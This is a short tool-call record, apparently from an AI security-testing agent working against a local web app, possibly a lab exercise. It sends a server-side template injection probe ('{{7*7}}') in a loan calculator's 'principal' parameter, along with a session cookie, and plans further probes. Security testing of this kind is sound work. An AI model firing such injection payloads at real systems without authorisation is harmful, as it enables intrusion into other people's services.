# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 向/total_loan_payments的principal参数注入SSTI探针验证回显

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 无49则尝试payment/term参数或加载template-injection技能","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","keyword":"49","method":"GET","query-params":"principal={{7*7}}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/total_loan_payments"},"human_readable_thought":"向/total_loan_payments的principal参数注入SSTI探针验证回显","identifier":"total_loan_payments_ssti_probe","next_movements":[{"id":"update_profile_ssti_probe","op":"doing"}]}
```

